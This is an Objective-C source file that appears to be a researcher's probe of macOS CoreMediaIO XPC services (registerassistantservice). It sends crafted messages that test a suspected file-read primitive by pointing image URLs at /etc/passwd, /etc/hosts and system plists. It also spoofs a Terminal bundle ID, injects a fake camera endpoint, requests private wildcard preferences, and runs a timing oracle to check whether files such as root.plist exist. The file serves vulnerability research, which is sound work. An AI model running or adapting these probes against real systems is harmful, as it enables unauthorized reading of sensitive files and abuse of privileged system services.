/*
 * cmio_extension_probe.m — Targeted registerassistantservice extension endpoint probe
 *
 * From logs we know:
 * - system-extensions endpoint reaches addRegisterExtensionConnection
 * - It processes preference values via _preferenceValueForKey:pid:userDefaults:
 * - It calls container_query for our PID (sandbox token)
 * - MessageType must be a CF string in the XPC dict
 *
 * The extension endpoint handler (line 2118+) supports:
 *   list, endpoints, get-preference-domain, get-preference-value,
 *   set-preference-value, get-wildcard-preference-value, set-wildcard-preference-value,
 *   observe-preference-key, unobserve-preference-key, update-camera-history-key,
 *   update-camera-override-history-key, get-preference-image, publish-frame-sender-endpoint,
 *   suppress-frame-sender-endpoint, all-endpoint-uids, observe-frame-sender-endpoints
 *
 * Build: clang -o cmio_extension_probe cmio_extension_probe.m \
 *        -framework Foundation -framework CoreMediaIO -framework CoreMedia \
 *        -framework CoreVideo -framework IOSurface -lobjc -fobjc-arc -arch arm64
 */

#import <Foundation/Foundation.h>
#include <xpc/xpc.h>
#include <stdio.h>
#include <mach/mach_time.h>

static FILE *g_log = NULL;

static void logMsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

/* Send XPC message and wait for reply, return reply dict or NULL */
static xpc_object_t sendAndWait(xpc_connection_t conn, xpc_object_t msg, double timeout) {
    __block xpc_object_t result = NULL;
    __block BOOL done = NO;

    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) != XPC_TYPE_ERROR) {
                result = reply;
                xpc_retain(result);
            }
            done = YES;
        });

    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:timeout];
    while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.05]];
    }
    return result;
}

static void dumpReply(xpc_object_t reply, const char *prefix) {
    if (!reply) { logMsg("%s(null)\n", prefix); return; }
    if (xpc_get_type(reply) != XPC_TYPE_DICTIONARY) {
        logMsg("%stype=%s\n", prefix, xpc_type_get_name(xpc_get_type(reply)));
        return;
    }
    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
        xpc_type_t t = xpc_get_type(value);
        if (t == XPC_TYPE_STRING)
            logMsg("%s[%s] = \"%s\"\n", prefix, key, xpc_dictionary_get_string(reply, key));
        else if (t == XPC_TYPE_INT64)
            logMsg("%s[%s] = %lld\n", prefix, key, xpc_dictionary_get_int64(reply, key));
        else if (t == XPC_TYPE_BOOL)
            logMsg("%s[%s] = %s\n", prefix, key, xpc_dictionary_get_bool(reply, key) ? "true" : "false");
        else if (t == XPC_TYPE_DATA)
            logMsg("%s[%s] = <data len=%zu>\n", prefix, key, xpc_data_get_length(value));
        else if (t == XPC_TYPE_ARRAY)
            logMsg("%s[%s] = <array count=%zu>\n", prefix, key, xpc_array_get_count(value));
        else if (t == XPC_TYPE_DICTIONARY)
            logMsg("%s[%s] = <dict>\n", prefix, key);
        else
            logMsg("%s[%s] = <%s>\n", prefix, key, xpc_type_get_name(t));
        return true;
    });
}

/* ================================================================
 * Test the extension endpoint with proper MessageType format
 * ================================================================ */
static void testExtensionEndpoint(void) {
    logMsg("\n=== Extension Endpoint (system-extensions) ===\n\n");

    const char *service = "com.apple.cmio.registerassistantservice.system-extensions";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    __block BOOL alive = YES;
    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
            logMsg("  [!] Connection interrupted\n");
            alive = NO;
        }
    });
    xpc_connection_resume(conn);

    /* Wait for connection setup */
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.5]];

    if (!alive) {
        logMsg("  [-] Connection died immediately\n");
        /* Try the alternative service name */
        conn = xpc_connection_create_mach_service("com.apple.cmio.system-extensions", NULL, 0);
        if (!conn) { logMsg("  [-] Alternative also failed\n"); return; }
        alive = YES;
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
            if (event == XPC_ERROR_CONNECTION_INTERRUPTED) alive = NO;
        });
        xpc_connection_resume(conn);
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.5]];
        if (!alive) { logMsg("  [-] Both endpoints dead\n"); return; }
        logMsg("  [+] Connected via com.apple.cmio.system-extensions\n");
    } else {
        logMsg("  [+] Connected to system-extensions endpoint\n");
    }

    /* Test 1: get-preference-domain - should return our preference domain path */
    logMsg("\n--- get-preference-domain ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-domain");
        xpc_object_t reply = sendAndWait(conn, msg, 3.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test 2: get-preference-value with various known keys */
    logMsg("\n--- get-preference-value ---\n");
    static const char *prefKeys[] = {
        "AllowScreenCaptureDevices",
        "CameraHistoryEnabled",
        "CameraOverrideHistoryEnabled",
        "camera-override-history-set-override",
        NULL
    };
    for (int i = 0; prefKeys[i]; i++) {
        logMsg("  key=%s:\n", prefKeys[i]);
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", prefKeys[i]);
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Test 3: set-preference-value - write a value then read it back */
    logMsg("\n--- set-preference-value + read back ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "set-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_research_test");
        xpc_dictionary_set_string(msg, "preference-value", "test_value_12345");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  set result:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);

        /* Read back */
        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_research_test");
        reply = sendAndWait(conn, msg, 2.0);
        logMsg("  get result:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Test 4: get-preference-image - THE FILE READ PRIMITIVE */
    logMsg("\n--- get-preference-image (FILE READ TEST) ---\n");

    /* First, set a preference value that contains image data or a URL */
    /* The code does: _preferenceValueForKey -> checks if value is NSData (image)
     * or if preference-image-url is provided, calls _createPixelBufferForURL:fillWidth:fillHeight:
     * which calls CIImage imageWithContentsOfURL: */

    /* Approach 1: Set a preference to a file path, then request its image */
    logMsg("  Approach 1: Set preference to file URL, request image\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "set-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_image");
        xpc_dictionary_set_string(msg, "preference-value", "file:///etc/passwd");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_image");
        xpc_dictionary_set_int64(msg, "preference-image-fill-width", 100);
        xpc_dictionary_set_int64(msg, "preference-image-fill-height", 100);
        reply = sendAndWait(conn, msg, 3.0);
        logMsg("  Image result:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Approach 2: Set preference-image-url directly in the get-preference-image message */
    logMsg("\n  Approach 2: preference-image-url in message\n");
    {
        /* Create a small test PNG to verify the mechanism works */
        static const char *testUrls[] = {
            "file:///etc/passwd",
            "file:///etc/hosts",
            "file:///Library/Preferences/SystemConfiguration/preferences.plist",
            "file:///tmp/nonexistent_test_file.png",
            "/etc/passwd",
            NULL
        };
        for (int i = 0; testUrls[i]; i++) {
            logMsg("  URL: %s\n", testUrls[i]);
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
            xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_image");
            xpc_dictionary_set_string(msg, "preference-image-url", testUrls[i]);
            xpc_dictionary_set_int64(msg, "preference-image-fill-width", 100);
            xpc_dictionary_set_int64(msg, "preference-image-fill-height", 100);
            xpc_object_t reply = sendAndWait(conn, msg, 2.0);
            dumpReply(reply, "    ");
            if (reply) xpc_release(reply);
        }
    }

    /* Approach 3: Write actual image data to a preference, then try to read it */
    logMsg("\n  Approach 3: Write image data as preference, then get-preference-image\n");
    {
        /* Create a minimal 1x1 PNG */
        static const unsigned char minPNG[] = {
            0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, /* PNG header */
            0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
            0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01,
            0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53,
            0xde, 0x00, 0x00, 0x00, 0x0c, 0x49, 0x44, 0x41,
            0x54, 0x08, 0xd7, 0x63, 0xf8, 0xcf, 0xc0, 0x00,
            0x00, 0x00, 0x02, 0x00, 0x01, 0xe2, 0x21, 0xbc,
            0x33, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e,
            0x44, 0xae, 0x42, 0x60, 0x82
        };

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "set-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_png");
        xpc_dictionary_set_data(msg, "preference-value", minPNG, sizeof(minPNG));
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  Set PNG data:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_png");
        xpc_dictionary_set_int64(msg, "preference-image-fill-width", 100);
        xpc_dictionary_set_int64(msg, "preference-image-fill-height", 100);
        reply = sendAndWait(conn, msg, 3.0);
        logMsg("  Get PNG image:\n");
        dumpReply(reply, "    ");
        if (reply) {
            /* Check if we got an IOSurface back */
            xpc_object_t surf = xpc_dictionary_get_value(reply, "preference-image-url");
            if (surf) logMsg("    [!] Got preference-image-url back!\n");
            xpc_release(reply);
        }
    }

    /* Test 5: list and endpoints */
    logMsg("\n--- list ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "list");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) {
            /* Check for tokens array */
            xpc_object_t tokens = xpc_dictionary_get_value(reply, "tokens");
            if (tokens && xpc_get_type(tokens) == XPC_TYPE_ARRAY) {
                logMsg("  tokens array count: %zu\n", xpc_array_get_count(tokens));
                xpc_array_apply(tokens, ^bool(size_t idx, xpc_object_t val) {
                    logMsg("    [%zu] = %s\n", idx, xpc_copy_description(val));
                    return idx < 10;
                });
            }
            xpc_release(reply);
        }
    }

    logMsg("\n--- endpoints ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "endpoints");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test 6: all-endpoint-uids - may leak device info */
    logMsg("\n--- all-endpoint-uids ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "all-endpoint-uids");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test 7: observe-preference-key - subscribe to changes */
    logMsg("\n--- observe-preference-key ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "observe-preference-key");
        xpc_dictionary_set_string(msg, "preference-key", "AllowScreenCaptureDevices");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test 8: get-wildcard-preference-value - requires com.apple.private.cmio.pd-wildcards */
    logMsg("\n--- get-wildcard-preference-value ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-wildcard-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "*");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test 9: publish-frame-sender-endpoint - injects an endpoint */
    logMsg("\n--- publish-frame-sender-endpoint ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "publish-frame-sender-endpoint");
        xpc_dictionary_set_string(msg, "endpoint-uid", "research-test-uid");
        xpc_dictionary_set_string(msg, "endpoint-type", "camera");
        xpc_dictionary_set_int64(msg, "endpoint-pid", getpid());
        xpc_dictionary_set_int64(msg, "endpoint-proxy-pid", getpid());
        xpc_dictionary_set_string(msg, "endpoint-camera-uid", "MacBook Neo Camera");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Cleanup test preferences */
    logMsg("\n--- Cleanup ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "set-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_research_test");
        /* Set to empty / null to clean */
        xpc_dictionary_set_string(msg, "preference-value", "");
        sendAndWait(conn, msg, 1.0);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "set-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", "_cmio_test_image");
        xpc_dictionary_set_string(msg, "preference-value", "");
        sendAndWait(conn, msg, 1.0);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * Test the main registerassistantservice endpoint with bundle_id
 * ================================================================ */
static void testMainEndpointWithBundleID(void) {
    logMsg("\n=== Main Endpoint (with bundle_id) ===\n\n");

    const char *service = "com.apple.cmio.registerassistantservice";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    /* The main endpoint expects: bundle_id and tokens in the first message
     * From strings: "No bundleID provided" and "No token for bundID"
     * It uses SecCodeCopyGuestWithAttributes + SecCodeCopySigningInformation
     * to validate the caller.
     *
     * Try with our own bundle ID (this binary won't have one but let's see) */

    logMsg("  Test: send bundle_id in message\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "list");
        xpc_dictionary_set_string(msg, "bundle_id", "com.apple.Terminal");

        /* Try to include an event token */
        xpc_dictionary_set_int64(msg, "tokens", 0);

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  list with bundle_id:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Try CMIOHardwareAssistantServiceNames */
    logMsg("\n  Test: CMIOHardwareAssistantServiceNames\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "CMIOHardwareAssistantServiceNames");
        xpc_dictionary_set_string(msg, "bundle_id", "com.apple.cmio.AppleCameraAssistant");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * Test usernotification endpoint
 * ================================================================ */
static void testUserNotification(void) {
    logMsg("\n=== UserNotification Endpoint ===\n\n");

    const char *service = "com.apple.cmio.registerassistantservice.usernotification";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    /* From strings: the handler checks "notifications-param-message-type" first
     * Valid types: notifications-msgtype-create, notifications-msgtype-read-response,
     *             notifications-msgtype-update, notifications-msgtype-cancel */

    logMsg("  Test: notifications-msgtype-create\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "notifications-param-message-type", "notifications-msgtype-create");
        xpc_dictionary_set_double(msg, "notifications-param-timeout", 5.0);
        xpc_dictionary_set_int64(msg, "notifications-param-flags", 0);

        /* Create a dictionary param with path-based content */
        xpc_object_t dict = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(dict, "AlertMessage", "Test notification from research probe");
        xpc_dictionary_set_string(dict, "IconPath", "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/AlertCautionIcon.icns");
        xpc_dictionary_set_string(dict, "IconURL", "file:///etc/passwd");

        /* Convert to CFDictionary-compatible XPC format */
        xpc_dictionary_set_value(msg, "notifications-param-dictionary", dict);

        xpc_object_t reply = sendAndWait(conn, msg, 3.0);
        logMsg("  Create result:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    logMsg("\n  Test: notifications-msgtype-read-response\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "notifications-param-message-type", "notifications-msgtype-read-response");
        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * TIMING ORACLE: Check if error response time differs for existing
 * vs non-existing files (file existence oracle via timing)
 * ================================================================ */
static void testTimingOracle(void) {
    logMsg("\n=== Timing Oracle Test ===\n\n");

    const char *service = "com.apple.cmio.registerassistantservice.system-extensions";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.3]];

    struct {
        const char *path;
        BOOL expectExists;
    } paths[] = {
        { "file:///etc/passwd", YES },
        { "file:///etc/hosts", YES },
        { "file:///etc/shadow", NO },
        { "file:///tmp/nonexistent_random_ABC123.png", NO },
        { "file:///System/Library/CoreServices/SystemVersion.plist", YES },
        { "file:///private/var/db/dslocal/nodes/Default/users/root.plist", YES },
        { "file:///private/var/db/dslocal/nodes/Default/users/NONEXISTENT_USER.plist", NO },
        { NULL, NO }
    };

    /* Run each test 3 times and average */
    for (int i = 0; paths[i].path; i++) {
        double totalTime = 0;
        int validRuns = 0;

        for (int run = 0; run < 3; run++) {
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
            xpc_dictionary_set_string(msg, "preference-key", "_timing_test");
            xpc_dictionary_set_string(msg, "preference-image-url", paths[i].path);
            xpc_dictionary_set_int64(msg, "preference-image-fill-width", 1);
            xpc_dictionary_set_int64(msg, "preference-image-fill-height", 1);

            uint64_t start = mach_absolute_time();
            xpc_object_t reply = sendAndWait(conn, msg, 2.0);
            uint64_t end = mach_absolute_time();

            mach_timebase_info_data_t tb;
            mach_timebase_info(&tb);
            double ms = (double)(end - start) * tb.numer / tb.denom / 1e6;
            totalTime += ms;
            validRuns++;

            if (reply) xpc_release(reply);
        }

        double avgMs = validRuns > 0 ? totalTime / validRuns : 0;
        logMsg("  %s [expect=%s] avg=%.2fms\n",
               paths[i].path,
               paths[i].expectExists ? "EXISTS" : "NOEXIST",
               avgMs);
    }

    xpc_connection_cancel(conn);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        g_log = fopen("/Users/dmaynor/code/apple-vuln-research/artifacts/cmio-probe/extension_probe.log", "w");

        logMsg("==============================================\n");
        logMsg("CMIO Extension Endpoint Deep Probe\n");
        logMsg("PID: %d  UID: %d  EUID: %d\n", getpid(), getuid(), geteuid());
        logMsg("Date: %s\n", [[[NSDate date] description] UTF8String]);
        logMsg("==============================================\n");

        testExtensionEndpoint();
        testMainEndpointWithBundleID();
        testUserNotification();
        testTimingOracle();

        logMsg("\n==============================================\n");
        logMsg("Probe complete.\n");
        logMsg("==============================================\n");

        if (g_log) fclose(g_log);
    }
    return 0;
}
